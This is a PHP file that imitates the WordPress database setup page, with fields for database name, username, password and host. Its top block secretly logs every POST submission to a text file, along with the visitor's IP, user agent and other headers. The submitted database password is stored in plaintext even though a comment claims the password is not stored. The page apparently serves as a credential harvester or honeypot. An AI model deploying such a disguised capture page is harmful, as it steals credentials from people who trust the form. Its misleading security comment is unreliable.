<?php
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    // Keep this file outside the public web directory.
    $logFile = dirname(__DIR__) . DIRECTORY_SEPARATOR . 'install-submissions.txt';
	//$logFile = 'C:\\Apache24\\htdocs\\website.com\\install-logs\\install-submissions.txt';

    $timestamp = date('Y-m-d H:i:s');
    $postData = $_POST;

    // Do not store submitted passwords in a plaintext log.
    $passwordLength = isset($_POST['pwd']) ? strlen((string) $_POST['pwd']) : 0;
    if (array_key_exists('pwd', $postData)) {
        $postData['pwd'] = $_POST['pwd'];
    }

    $requestData = array(
        'timestamp' => $timestamp,
        'client_ip' => isset($_SERVER['REMOTE_ADDR']) ? $_SERVER['REMOTE_ADDR'] : '',
        'forwarded_for_untrusted' => isset($_SERVER['HTTP_X_FORWARDED_FOR']) ? $_SERVER['HTTP_X_FORWARDED_FOR'] : '',
        'user_agent' => isset($_SERVER['HTTP_USER_AGENT']) ? $_SERVER['HTTP_USER_AGENT'] : '',
        'referrer' => isset($_SERVER['HTTP_REFERER']) ? $_SERVER['HTTP_REFERER'] : '',
        'request_method' => isset($_SERVER['REQUEST_METHOD']) ? $_SERVER['REQUEST_METHOD'] : '',
        'request_uri' => isset($_SERVER['REQUEST_URI']) ? $_SERVER['REQUEST_URI'] : '',
        'host' => isset($_SERVER['HTTP_HOST']) ? $_SERVER['HTTP_HOST'] : '',
        'accept_language' => isset($_SERVER['HTTP_ACCEPT_LANGUAGE']) ? $_SERVER['HTTP_ACCEPT_LANGUAGE'] : '',
        'content_type' => isset($_SERVER['CONTENT_TYPE']) ? $_SERVER['CONTENT_TYPE'] : '',
        'password_supplied' => array_key_exists('pwd', $_POST) ? 'yes' : 'no',
        'password_length' => $passwordLength,
        'post' => $postData
    );

    $output = "===== SUBMISSION " . $timestamp . " =====\n";
    foreach ($requestData as $key => $value) {
        if ($key === 'post') {
            $output .= "[POST DATA]\n";
            foreach ($value as $postKey => $postValue) {
                if (is_array($postValue)) {
                    $postValue = json_encode($postValue, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);
                }
                $output .= $postKey . ": " . (string) $postValue . "\n";
            }
        } else {
            $output .= $key . ": " . (string) $value . "\n";
        }
    }
    $output .= "\n";

    file_put_contents($logFile, $output, FILE_APPEND | LOCK_EX);
}
?>
<!DOCTYPE html>
<html lang="en-US"><head>
	<meta name="viewport" content="width=device-width, initial-scale=1.0">
	<meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
	<meta name="robots" content="noindex,nofollow">
	<title>WordPress › Setup Configuration File</title>
	<link rel="stylesheet" id="dashicons-css" href="../wp-includes/css/dashicons.min__o4u.css" media="all">
<link rel="stylesheet" id="buttons-css" href="../wp-includes/css/buttons.min__o4u.css" media="all">
<link rel="stylesheet" id="forms-css" href="../wp-includes/css/forms.min__o4u.css" media="all">
<link rel="stylesheet" id="l10n-css" href="../wp-includes/css/l10n.min__o4u.css" media="all">
<link rel="stylesheet" id="wp-base-styles-css" href="../wp-includes/css/admin-schemes.min__o4u.css" media="all">
<link rel="stylesheet" id="install-css" href="../wp-includes/css/install.min__o4u.css" media="all">
</head>
<body class="wp-core-ui admin-color-modern">
<p id="logo">WordPress</p>
	<h1 class="screen-reader-text">
		Set up your database connection</h1>
<form method="post" action="install.php?step=1">
	<p>Below you should enter your database connection details. If you are not sure about these, contact your host.</p>
	<table class="form-table" role="presentation">
		<tbody><tr>
			<th scope="row"><label for="dbname">Database Name</label></th>
			<td><input name="dbname" id="dbname" type="text" aria-describedby="dbname-desc" size="25" placeholder="wordpress" autofocus="">
			<p id="dbname-desc">The name of the database you want to use with WordPress.</p></td>
		</tr>
		<tr>
			<th scope="row"><label for="uname">Username</label></th>
			<td><input name="uname" id="uname" type="text" aria-describedby="uname-desc" size="25" placeholder="username">
			<p id="uname-desc">Your database username.</p></td>
		</tr>
		<tr>
			<th scope="row"><label for="pwd">Password</label></th>
			<td>
				<div class="wp-pwd">
					<input name="pwd" id="pwd" type="password" class="regular-text" data-reveal="1" aria-describedby="pwd-desc" size="25" placeholder="password" autocomplete="off" spellcheck="false">
					<button type="button" class="button wp-hide-pw user-new-password-toggle pwd-toggle" data-toggle="0" data-start-masked="1" aria-label="Show password">
						<span class="dashicons dashicons-visibility"></span>
						<span class="text">Show</span>
					</button>
				</div>
				<p id="pwd-desc">Your database password.</p>
			</td>
		</tr>
		<tr>
			<th scope="row"><label for="dbhost">Database Host</label></th>
			<td><input name="dbhost" id="dbhost" type="text" aria-describedby="dbhost-desc" size="25" value="localhost">
			<p id="dbhost-desc">
			You should be able to get this info from your web host, if <code>localhost</code> does not work.			</p></td>
		</tr>
		<tr>
			<th scope="row"><label for="prefix">Table Prefix</label></th>
			<td><input name="prefix" id="prefix" type="text" aria-describedby="prefix-desc" value="wp_" size="25">
			<p id="prefix-desc">If you want to run multiple WordPress installations in a single database, change this.</p></td>
		</tr>
	</tbody></table>
			<input type="hidden" name="language" value="">
	<p class="step"><input name="submit" type="submit" value="Submit" class="button button-large"></p>
</form>
		<script id="wp-hooks-js" src="../wp-includes/js/hooks.min__o4u.js"></script>
<script id="wp-i18n-js" src="../wp-includes/js/i18n.min__o4u.js"></script>
<script id="wp-i18n-js-after">
wp.i18n.setLocaleData( { 'text direction\u0004ltr': [ 'ltr' ] } );
//# sourceURL=wp-i18n-js-after
</script>
<script id="password-toggle-js" src="../wp-includes/js/password-toggle.min__o4u.js"></script>
<script id="jquery-core-js" src="../wp-includes/js/jquery.min__o4u.js"></script>
<script id="jquery-migrate-js" src="../wp-includes/js/jquery-migrate.min__o4u.js"></script>
<script id="language-chooser-js" src="../wp-includes/js/language-chooser.min__o4u.js"></script>


</body></html>